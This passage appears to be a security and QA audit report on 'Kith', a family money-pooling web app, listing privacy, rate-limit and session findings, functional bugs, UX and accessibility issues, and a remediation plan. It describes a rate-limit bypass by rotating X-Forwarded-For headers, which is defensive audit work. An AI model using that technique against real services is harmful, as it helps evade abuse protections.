### SEC-004 — Member-to-member privacy — HIGH

A plain member can call `/members/:id/contribution-summary` for any other member and see their totals per pool (S3d), even though the ledger UI hides other people's entries from members. The member detail endpoint returns other members' **email, date of birth, country, timezone and bio** (S3e). **Fix:** decide what members may see (probably name and paid/unpaid status) and enforce it in the serializers.

### SEC-005 — Public pages expose totals — MEDIUM

Without logging in, an invite link's preview returns the workspace name, the inviter and **each active pool's confirmed total** (S6). The public event page returns the budget, the confirmed total and the progress (S12). The event page looks like an intentional share feature, so this finding is about informed consent: tell admins what a public link exposes and remove totals from the invite preview.

### SEC-006 — Rate-limit bypass via `X-Forwarded-For` — MEDIUM (conditional)

`app.set('trust proxy', 1)` trusts the left-most forwarded hop. Hitting the API directly, a rotating `X-Forwarded-For` gave 8× 401 and never 429. A fixed one hit 429 on the 6th attempt (S10). This is safe only if the API is reachable **exclusively** through exactly one proxy that overwrites the header. Verify on the hosting platform.

### SEC-007 — Token in localStorage — MEDIUM

`kith-auth` persists `access_token` in `localStorage`. Any XSS reads it. XSS was **not** found (SEC-010 pass), so this is defence in depth. Together with SEC-002 it means a stolen token cannot be revoked. The refresh cookie is correctly `HttpOnly; SameSite=Strict; Path=/v1/auth/refresh` (S8).

### SEC-008 — Raw DB errors in 500 responses — LOW

E.g. `"Failed to create ledger entry: numeric field overflow"` and `duplicate key value violates unique constraint "ledger_entries_idempotency_key_key"`. Return a generic message with the request ID.

### Security checks that passed

| Check | Result |
|---|---|
| Admin of workspace B swaps IDs to reach workspace A (workspace, ledger, container, entry, confirm) | all **404** ✔ (S2) |
| Member reads another member's entry / confirms | **403** ✔ (S3a) |
| Member promotes self | **403** ✔ (S3b) |
| Removed member, immediately and after 31 s | **404**, no writes ✔ (S4, and UI [UX-047](audit-evidence/UX-047-removed-member-after-reload.png)) |
| Last admin demotes self | **422** with a clear message ✔ (S5) |
| Invite reused by a second person or by an existing member | **422** ✔ (S6, and UI [UX-045](audit-evidence/UX-045-reused-invite-link.png)) |
| HTML/script in pool names and notes on 6 screens | rendered as text, no script executed ✔ ([SEC-010](audit-evidence/SEC-010-xss-payload-rendered-as-text.png)) |
| Member opening another workspace's pool by URL | no data leaked ✔ ([UX-051](audit-evidence/UX-051-foreign-container-url.png)) |
| Member opening admin routes (`/app/disputes`, settings, groups, participants, cycles) | redirected ✔ |

---

## 9. Functional defects

### BUG-007 — Payment fails when the optional note is blank — CRITICAL (workflow blocker)

| Field | Detail |
|---|---|
| Page | *Record Contribution* (member and admin) |
| Steps | Fill Amount 15000, leave **Notes (optional)** empty, Submit. |
| Expected | Entry recorded. |
| Actual | `400 VALIDATION_FAILED "Expected string, received null" field: note`. The user sees a toast reading **"Request failed with status code 400"** and nothing else. |
| Impact | Most people won't type a note, so most first payments will fail with no explanation. This is likely the first thing a pilot family hits. |
| Root cause | Frontend sends `note: null`; validator is `z.string().optional()` (accepts `undefined`, not `null`). |
| Remediation | `z.string().nullish()` or send `undefined`. Map validation errors to field messages. |
| Evidence | ![Member](audit-evidence/BUG-007-blank-note-rejected-member.png) ![Admin](audit-evidence/BUG-007-blank-note-rejected-admin.png) |

### BUG-006 — "Create workspace" silently does nothing — HIGH

Leaving the optional *Family type* select at its placeholder sends `""`, which `z.enum(...).optional()` rejects on the client. No error is displayed and the button just doesn't work. A new founder-user's very first action fails silently. In the Playwright run, 0 workspaces were created until a type was picked.
![Create workspace blocked](audit-evidence/BUG-006-create-workspace-silently-blocked.png)

### BUG-010 — Admin pages can't be refreshed or linked to — HIGH

`AdminRoute` evaluates `useIsAdmin()` before the membership has loaded (membership isn't persisted), so a refresh or direct link to `/app/disputes`, workspace settings or groups bounces the admin to the dashboard. A notification link to "review this dispute" will therefore not work.
![Bounced](audit-evidence/BUG-010-admin-deep-link-bounced-to-dashboard.png)

### BUG-017 — Expired session looks like "you have no workspace" — MEDIUM

With an expired access token, the app lands on `/workspace/select` showing only **"Create new workspace"**. There is no "your session expired, sign in again" message. A returning admin is invited to create a duplicate family workspace.
![Expired session](audit-evidence/UX-014-expired-session-landing.png)

### BUG-019, BUG-020, BUG-021 — LOW

- `/app/containers/not-a-uuid/ledger` shows the empty state "No contributions yet — Record the first contribution" instead of "Pool not found" ([UX-052](audit-evidence/UX-052-malformed-container-url.png)).
- `LandingPage.tsx` posts to `/v1/public/track-visit`. The backend has no such route, so every landing visit logs a 404 (`explore/browser-issues.json`).
- The invite modal displays the raw 48-character token instead of the link (the Copy button does copy the full URL). Because the "copied" state compares against the token but is set with the URL, the tick never appears ([UX-041](audit-evidence/UX-041-invite-modal-link-created.png)).

---

## 10. First-time-user UX audit

Walked as **Ngozi**, a first-time admin setting up her family's contributions, and **Chiamaka**, a relative who receives an invite link on WhatsApp.

### Onboarding (sign-up → workspace)

| Observation | Impact | Rec |
|---|---|---|
| Password hint says "at least 8 characters". Other rules (upper case, digit) appear only after failing ([UX-012](audit-evidence/UX-012-password-rules-hidden-until-error.png)) | Friction at step 1 | Show all rules up front with live ticks |
| Duplicate email shows a clear toast, "An account with this email already exists. Sign in instead." ([UX-013](audit-evidence/UX-013-duplicate-email-signup.png)) | ✔ good | Make "Sign in" a link in the toast |
| Create-workspace form: Family type looks optional but blocks submit silently (BUG-006); base currency has no explanation ([UX-001](audit-evidence/UX-001-onboarding-create-workspace.png)) | Abandonment | Explain "All amounts are totalled in this currency. You can't change it later." |
| First dashboard: counters (1 member, 1 admin, 0 proxies) and "Member Engagement: **1 inactive**", which refers to Ngozi herself. No "Create your first pool" or "Invite your family" call to action ([UX-002](audit-evidence/UX-002-first-dashboard-empty-workspace.png)) | Users don't know what to do next | Checklist empty state: ① Create a pool ② Invite family ③ Record first payment |

![First dashboard](audit-evidence/UX-002-first-dashboard-empty-workspace.png)

### Joining through an invite (worked end-to-end ✔)

The invite flow is the smoothest part of the product. Chiamaka opened the link logged out, saw "You're invited!" with the family name ([UX-042](audit-evidence/UX-042-invite-landing-logged-out.png)), created an account, was returned to the invite automatically ([UX-043](audit-evidence/UX-043-invite-after-signup-accept.png)), accepted it, and landed on the family dashboard ([UX-044](audit-evidence/UX-044-invitee-first-dashboard.png)). The DB showed role `member`. Gaps: the modal says "Anyone with an invite link can join this workspace", but each link works for one person only (UX-010). A second person using the same link is told only "invalid or has expired" (UX-009). The modal does tell the admin that links expire after 7 days.

### Financial terminology (where people will misread numbers)

| Term on screen | What it actually means | Likely misreading |
|---|---|---|
| "Pending" (status chip next to a member) | Member has **not paid**, or paid but unconfirmed | "Their payment is on its way" |
| "Pending ₦X" (card) | Sum of unconfirmed entries, in mixed currencies | Total owed |
| "0 Pending" (counter) | Number of **members** with unconfirmed status | Contradicts the ₦X card above |
| "Expected" | Sum of member targets | The budget (which is a different number) |
| "Progress 100%" vs "1326%" | Capped vs uncapped confirmed ÷ budget | Which one is true? |
| Contributor row "₦50,000 Pending" | Member's **target**, not what they paid ([desktop summary](audit-evidence/UX-062-desktop-1366-summary.png)) | "Tunde paid ₦50,000" when he paid ₦20,000 (BUG-016) |
| "Add Correction" | Adds a positive linked entry | "Fix the amount" (BUG-001) |
| "Resolve" (dispute) | Marks the entry as paid | "Close the dispute" (BUG-003) |

Recommendation: a single glossary-driven vocabulary: **Pledged · Paid (confirmed) · Awaiting confirmation · Not yet paid · Spent · Balance**. Show each member's *paid* and *target* side by side.

### Group coordination

- There is no way for an admin to **reject** a wrong pending entry. The only tools are dispute and correction, and both are broken (UX-004).
- The dispute list shows "—" where the amount and pool should be ([UX-030](audit-evidence/UX-030-dispute-list.png)), so an admin can't triage without opening each one.
- Recent activity and notifications lack names and context ("changed base_currency"; carry-forward notifications show a pool UUID).
- Ledger actions are icon-only (edit, dispute, correct), with no labels or tooltips on touch devices.

### Confirmations, empty, loading and error states

| State | Observation |
|---|---|
| Submit in flight | Button disables with a spinner ✔ ([UX-020](audit-evidence/UX-020-submit-in-flight.png)) |
| Duplicate | Clear warning ✔ ([UX-021](audit-evidence/UX-021-duplicate-warning.png)) |
| Server error (500 simulated by the test) | Toast reads "Request failed with status code 500" ([UX-022](audit-evidence/UX-022-server-error-on-submit.png)) |
| Timeout (simulated: the test let the server finish, then dropped the response) | Two stacked toasts: "timeout of 30000ms exceeded" and "Request failed with status code 500" ([UX-024](audit-evidence/UX-024-raw-timeout-and-500-toasts.png)). The user doesn't know whether the payment was saved |
| Offline | Red "No internet connection" banner ✔; Submit keeps spinning ([UX-023](audit-evidence/UX-023-offline-submit.png)) |
| Rate-limited boot (simulated 429 on every API call) | ✔ Good: a full-page "We can't reach Kith right now … You're still signed in. Try again in a moment." with a **Try again** button ([UX-055](audit-evidence/UX-055-rate-limited-boot.png)). The same pattern should be used for write failures |
| Removed from workspace | "Failed to load summary", no explanation ([UX-047](audit-evidence/UX-047-removed-member-after-reload.png)) |

**UX-002 recommendation:** never show axios messages. After a timeout on a money write, say "We couldn't confirm this was saved. Check the ledger before trying again." Send an idempotency key so a retry is safe (SEC-009).

---

## 11. UI, visual polish and responsive layout

Core screens (dashboard, pool, ledger, summary, members) were captured at three sizes with standard data. Each screen was checked for horizontal scroll, clipped text and off-screen controls.

| Viewport | Horizontal overflow | Clipped / off-screen |
|---|---|---|
| Desktop 1366 | none | none ✔ |
| Tablet 768 | none | none ✔ |
| Phone 390 | none | **Logout button off-screen on every page** (BUG-018) |

| Phone 390 — dashboard | Phone 390 — summary | Tablet 768 — ledger |
|---|---|---|
| ![](audit-evidence/UX-060-phone-390-dashboard.png) | ![](audit-evidence/UX-060-phone-390-summary.png) | ![](audit-evidence/UX-061-tablet-768-ledger.png) |

Other observations:

- **BUG-012:** a member's summary mixes their own figures (Confirmed ₦56,234, Expected ₦50,000) with group counters (3 confirmed), and the 8-figure pending amount overflows its card on phones. The PWA "Add Kith to your Home Screen" banner sits over the lower quarter of the phone screen on first load and hides the first Pending Confirmations row (it can be dismissed with "Got it") (UX-011). In the same screenshot the profile avatar is clipped at the right edge and the Logout button is off-screen (BUG-018).
  ![PWA banner covering the dashboard on a phone](audit-evidence/UX-063-pwa-banner-mobile-dashboard.png)
  ![Member mobile summary](audit-evidence/BUG-012-member-mobile-summary-mixed-scope-overflow.png)
- Very long pool names (220 characters) and a ₦9,999,999,999.99 amount didn't cause page-level horizontal scroll on a phone, and text wraps ([UX-050 summary](audit-evidence/UX-050-long-content-mobile-summary.png), [ledger](audit-evidence/UX-050-long-content-mobile-ledger.png), [dashboard](audit-evidence/UX-050-long-content-mobile-dashboard.png)).
- The visual design is clean and consistent: cards, a clear primary colour, generous spacing. Polish issues are concentrated in data presentation (mixed currencies in one list, figures without context) rather than styling.
- The landing page's reveal-on-scroll sections render blank in full-page captures and print. This is minor, but it affects link previews and screenshots that people share.

---

## 12. Accessibility

axe-core 4.10 with the WCAG 2.1 A/AA rules, run as a member (`api/05-axe-violations.json`):

| Screen | Critical | Serious |
|---|---|---|
| Dashboard | `button-name` ×2 | `color-contrast` ×1, `scrollable-region-focusable` ×1 |
| Ledger | `button-name` ×2, `select-name` ×1 | `color-contrast` ×1 |
| Summary | `button-name` ×2 | `color-contrast` ×3 |
| Record Contribution modal | `button-name` ×1, `select-name` ×1 | `color-contrast` ×1 |

Manual checks:

- **Form labels:** Amount and Currency are properly labelled. **Payment method (select) and Notes (textarea) have no accessible name.** The visible label isn't associated with the control. This also forced the Playwright suite to use placeholders.
- **Modal:** focus starts inside the dialog and Escape closes it ✔.
- **Keyboard:** the tab order is logical (sidebar → workspace switcher → search → icon buttons). 4 icon-only buttons on the dashboard have no name, title or aria-label (a screen reader announces just "button").
- Focus ring is visible ([UX-070](audit-evidence/UX-070-keyboard-focus-visible.png)).

**A11Y-001 remediation:** add `aria-label`s to icon buttons, link `<label htmlFor>` in the shared Select and Textarea components (one fix covers every form), and darken the muted text colours.

---

## 13. Reliability: network, browser and failure behaviour

| Scenario | Result |
|---|---|
| Double-click Submit on a slow (3 s) network | 1 row ✔ |
| API returns 500 on submit | Error toast, nothing persisted ✔ (message too technical) |
| Request times out | Raw "timeout of 30000ms exceeded" toast; user unsure whether saved ⚠ |
| Browser offline during submit | Offline banner ✔, spinner persists |
| Browser Back after logout | Returns to `/login` ✔ |
| Second tab after logout | Still able to record a payment ✘ (SEC-002) |
| Refresh on an admin page | Bounced to the dashboard ✘ (BUG-010) |
| Simulated 429 on boot | Friendly full-page message with a Try again button ✔ |
| **Per-IP rate limits (RISK-003)** | Auth 5/min **including token refresh**, general 200/min, invite-accept 10/hour keyed **before** auth. A family on one home Wi-Fi, or many users behind a Nigerian mobile carrier's NAT, share one IP. During my own single-user UI crawl, navigation hit 429s. Key the limits by user ID once authenticated, and exempt or raise the limit for `/refresh`. |
| No retry-safe writes (SEC-009) | The backend supports `X-Idempotency-Key`, but CORS `allowedHeaders` omits it and the frontend never sends it, so an automatic or manual retry after a timeout can double-record. |

---

## 14. Playwright end-to-end results

**Command:** `npx playwright test -c playwright.audit.config.ts` (from `frontend/`; config and specs in `frontend/e2e-audit/`)
**Result:** **22 tests · 14 passed · 8 failed · 3.8 min.** Every failure is an intentional assertion of correct behaviour that the app currently violates. Defects use `expect.soft` so that each test still runs to the end and collects all its evidence.

| Spec | Test | Result | Finding |
|---|---|---|---|
| 01-onboarding | UI sign-up + create workspace | ✘ | BUG-006 |
| 01-onboarding | Duplicate email, wrong password | ✔ | |
| 01-onboarding | Login, logout, back button, expired session | ✔ | BUG-017 (observed), SEC-007 |
| 02-money | £15 in an NGN workspace | ✘ | BUG-002 |
| 02-money | Blank optional note | ✘ | BUG-007 |
| 02-money | Double-click on a slow network | ✔ | |
| 02-money | Edit pending 1,000 → 500 | ✘ | BUG-005 |
| 02-money | Correction 50,000 → 5,000 | ✘ | BUG-001 |
| 02-money | Dispute own pending, admin resolves "not paid" | ✘ | BUG-003, BUG-010 |
| 02-money | API failure / offline during submit | ✔ | UX-002 |
| 03-invite-and-roles | Admin invite → signup → accept; link single-use | ✔ | UX-009/010 |
| 03-invite-and-roles | Member can't reach admin screens or confirm | ✔ | |
| 03-invite-and-roles | Removed member locked out | ✔ | UX-008 |
| 04-adversarial | XSS payloads render as text | ✔ | |
| 04-adversarial | Long names and amounts on a phone | ✔ | |
| 04-adversarial | Foreign / malformed pool URLs | ✔ | BUG-019 |
| 04-adversarial | Logout in one tab, act in another; Back | ✔ (records the defect as data) | SEC-002 |
| 04-adversarial | 429 on boot | ✔ | |
| 05-responsive-a11y | Core screens at 390 | ✘ | BUG-018 |
| 05-responsive-a11y | Core screens at 768 | ✔ | |
| 05-responsive-a11y | Core screens at 1366 | ✔ | |
| 05-responsive-a11y | axe scan + labels + keyboard | ✘ | A11Y-001 |

Artifacts: `audit-evidence/playwright/results.json` (machine-readable, with annotations holding DB read-backs), `audit-evidence/playwright/html-report/` (open `index.html`; includes traces of failures).

**Not covered by Playwright (covered by API probes instead):** expenses, recurring cycles (need clock control), base-currency change, precision/overflow, idempotency, anon-key access, CSV export. Not covered at all: see §16.

---

## 15. What works well

These are verified, not assumed:

- **Tenant isolation:** every cross-workspace ID swap returned 404, through the API and by URL in the browser.
- **Role enforcement:** members can't confirm, promote themselves, record for others, or open admin pages. The last admin can't demote themselves, and the message says why.
- **Duplicate protection:** 10 concurrent identical payments → 1 row. Double-click → 1 row. A clear duplicate warning.
- **Immutability:** confirmed entries can't be edited or deleted (enforced in the DB, not just the UI).
- **Invite flow:** logged-out → sign-up → back to the invite → accept → dashboard, with no dead ends. Links are single-use.
- **Removal:** access is revoked immediately, with no writes possible afterwards.
- **XSS:** React escaping held on six screens with script/HTML payloads.
- **Refresh cookie:** `HttpOnly; SameSite=Strict`, path-scoped.
- **Layout:** no horizontal scroll at 390, 768 or 1366 even with extreme content. Tablet and desktop are clean.
- **Modal accessibility basics:** focus starts inside the dialog and Escape closes it (full focus-trapping on Tab was not tested).

---

## 16. Limitations of this audit

- **Hosted environment not examined.** SEC-001 and SEC-006 depend on the production Supabase grants and the hosting proxy. I reproduced them against a faithful local emulation with Supabase defaults, not against the real project.
- **Supabase Storage, Resend email, Google OAuth and push notifications** were unavailable in the sandbox and are untested (uploads, verification/reset emails, invite emails, Google sign-in, web push).
- **Recurring cycles** were tested by advancing the worker's clock, not by waiting real months. Cron scheduling itself was not observed over time.
- **Single machine:** real multi-device concurrency and real network conditions (3G, captive portals) were simulated, not measured. No load or performance testing beyond the concurrency probes.
- **Browsers:** Chromium only (no Safari/iOS, which matters for a PWA in Nigeria where many users are on iPhone or Android Chrome). Fonts fell back because Google Fonts was blocked, so the screenshots don't show the final typography.
- **Not exercised:** groups, tasks, timeline, search, proxies (members managed by someone else), workspace deletion/restore, the "recently deleted" bin, notification preferences, the PWA service worker offline cache.
- **The UI crawl and Playwright suite used scripted personas.** The UX observations are an expert review, not a study with real users.
- One earlier sub-check (whether a request that times out *after* committing leaves an orphan row) was inconclusive in my harness, so it is not reported as a finding. SEC-009 covers the underlying risk.

---

## 17. Remediation plan

### 17.1 Must resolve before any external user (blocking)

| # | Item | Why it blocks | Rough size |
|---|---|---|---|
| 1 | **SEC-001** enable RLS on all tables and revoke anon/authenticated grants; verify in Supabase Security Advisor | Possible full read/write of every family's data | Small (one migration) |
| 2 | **BUG-007** accept `null` for optional note | First payment fails | Trivial |
| 3 | **BUG-002** restrict to the base currency (or real FX); compute `base_amount` server-side; validate ISO codes | Silent under-crediting; total inflation | Small → Medium |
| 4 | **BUG-005** recompute `base_amount` on edit (falls out of #3) | Displayed ≠ counted | Trivial once #3 is done |
| 5 | **BUG-001** define correction semantics (supersede or signed delta) and fix the modal copy | "Fixing" a mistake makes it worse | Medium |
| 6 | **BUG-003** dispute outcomes; never count unconfirmed entries as paid | Bypasses the confirmation control | Medium |
| 7 | **BUG-004** separate expenses from contributions in all totals | Wrong balances | Small |
| 8 | **BUG-008** assign `cycle_id` server-side; create targets on add/convert; fix carry-forward — **or hide recurring pools until fixed** | Paying members shown as growing debtors | Medium (or trivial to hide) |
| 9 | **SEC-002** revoke the session on logout; sync logout across tabs | Logout doesn't log out | Small |
| 10 | **BUG-006** make create-workspace work with an empty Family type, and show form errors | First action fails silently | Trivial |
| 11 | **BUG-013** lock the base currency once money exists | One click relabels all money | Trivial |

### 17.2 Top 5 technical fixes

1. RLS + grant revocation (SEC-001).
2. **The server owns all money math:** currency validation, `base_amount`, rounding/limits (BUG-002/005/014).
3. **One ledger-arithmetic module** used by every summary: contributions − expenses ± corrections; only confirmed entries count; disputes have outcomes (BUG-001/003/004/011). Cover it with property tests.
4. Recurring: server-side cycle assignment and idempotent carry-forward (BUG-008).
5. Session revocation + idempotency header through CORS + per-user rate limits (SEC-002, SEC-009, RISK-003).

### 17.3 Top 5 UX fixes

1. **Human error messages** everywhere money is written; never show axios text; a "not sure it saved" state after timeouts (UX-002).
2. **One financial vocabulary and one summary model:** Pledged / Paid / Awaiting confirmation / Not yet paid / Spent / Balance, with a member's *paid vs target* side by side (BUG-011/012/016).
3. **First-run guidance:** a checklist empty state (create pool → invite → record payment); don't call the new admin "inactive" (UX-001).
4. **Admin review tools:** Reject on pending entries; dispute outcomes; the amount and pool in the dispute list; labelled ledger actions (UX-004, UX-007).
5. **Mobile and accessibility pass:** keep Logout reachable at 390px (move it into the menu), make the PWA banner smaller or delay it until the second visit so it doesn't cover content, label the Select and Textarea components and icon buttons (BUG-018, A11Y-001, UX-011).

### 17.4 Can wait (after a pilot starts)

CSV formula escaping (SEC-003) *before treasurers export*; member-privacy rules (SEC-004); public-page disclosure copy (SEC-005); token storage hardening (SEC-007); DB error text (SEC-008); idempotency edge cases (BUG-015); confirm race (RISK-002); timezone boundaries (RISK-004); invite copy and reuse messaging (UX-009/010, BUG-021); malformed-URL state (BUG-019); track-visit 404 (BUG-020); landing-page reveal animation; near-duplicate detection.

---

## 18. Answers to the direct questions

**1. Can this be demonstrated to a founder or investor today?**
Yes, but only on a rehearsed path. Use one currency, always type a note, never use edit, correction or dispute, avoid recurring pools, and navigate to admin pages by clicking. The invite → join flow and the confirm flow demo well. An unscripted "let me try recording a payment" will hit BUG-007 on the first try.

**2. Can real users use it?**
No, not yet. The first payment fails without a note, and the totals that families would rely on can be wrong in five different ways (currency, corrections, disputes, edits, expenses). In families, money errors turn into interpersonal conflict, so this is a higher bar than for a typical SaaS product.

**3. Where will first-time users get confused?**
The create-workspace button that does nothing (BUG-006). The empty first dashboard with no next step. The word "Pending", which means three different things. "Expected" vs budget. Progress shown as 100% on one screen and 1326% on another. The correction modal's contradictory instructions. Raw error messages. Admin pages that don't survive a refresh.

**4. Where will users distrust the financial information?**
Wherever they can compare two numbers: the pool card vs the summary (BUG-011), the ledger vs the summary after an edit (BUG-005), the member row showing their target as if it were paid (BUG-016), a diaspora member's £ payment showing as ₦15 (BUG-002), and every recurring member being shown as overdue with growing arrears (BUG-008). Once someone notices one wrong number, they stop trusting all of them.

**5. Top 5 UX fixes:** see §17.3.

**6. Top 5 technical fixes:** see §17.2.

**7. What must be resolved before external users?** The 11 items in §17.1. The first two (RLS and the null note) are under an hour of work together and should go first.

**8. What can wait?** See §17.4.

---

## Appendix A — Evidence index and how to re-run

```
audit-evidence/
├── *.png                       screenshots named by finding ID (BUG-*, SEC-*, UX-*)
├── api/
│   ├── 00-smoke.json           stack smoke test
│   ├── 01-financial-probes.json F1–F11, X1 (HTTP log + DB read-backs)
│   ├── 02-security-probes.json  S1–S12
│   ├── 02-ledger-export.csv     CSV export containing the injected formula
│   ├── 03/04/05-*.json          recurring cycle probes (R1–R3)
│   └── 05-axe-violations.json   accessibility scan
├── explore/                    scripted crawl of every route (admin/member × desktop/phone) + browser-issues.json
├── playwright/
│   ├── results.json            full run, with annotations
│   └── html-report/            open index.html (traces for failures)
└── scripts/                    the probe scripts (Node; use backend/node_modules)
frontend/
├── playwright.audit.config.ts
└── e2e-audit/                  01-onboarding … 05-responsive-a11y specs + support.ts
```

**Note on the logs:** the JSON files contain JWTs and an anon key. They are sandbox credentials signed with a throwaway local secret, for users that existed only in the local database; they grant access to nothing outside that sandbox. No real project URL, API key or personal data is included. `playwright/test-results/` (duplicate raw traces) is not committed; the same traces are inside `playwright/html-report/`.

**Re-running (local only; never point these at production):**

1. Start Postgres, Redis, Supabase Auth + PostgREST (or `supabase start`), the backend (`node start-all.js`) and the frontend (`npm run dev`).
2. API probes: `node audit-evidence/scripts/fin-probes.js` (likewise `sec-probes.js`, `recurring-probe*.js`). They create their own `audit+…@kith.test` users.
3. E2E: `cd frontend && PLAYWRIGHT_CHROMIUM_PATH=<chromium> npx playwright test -c playwright.audit.config.ts`. `support.ts` expects the API at `localhost:3000`, the app at `localhost:5173`, and a local `pg` connection for DB read-backs. The accessibility spec loads `axe-core` from a path set at the top of `05-responsive-a11y.spec.ts`.
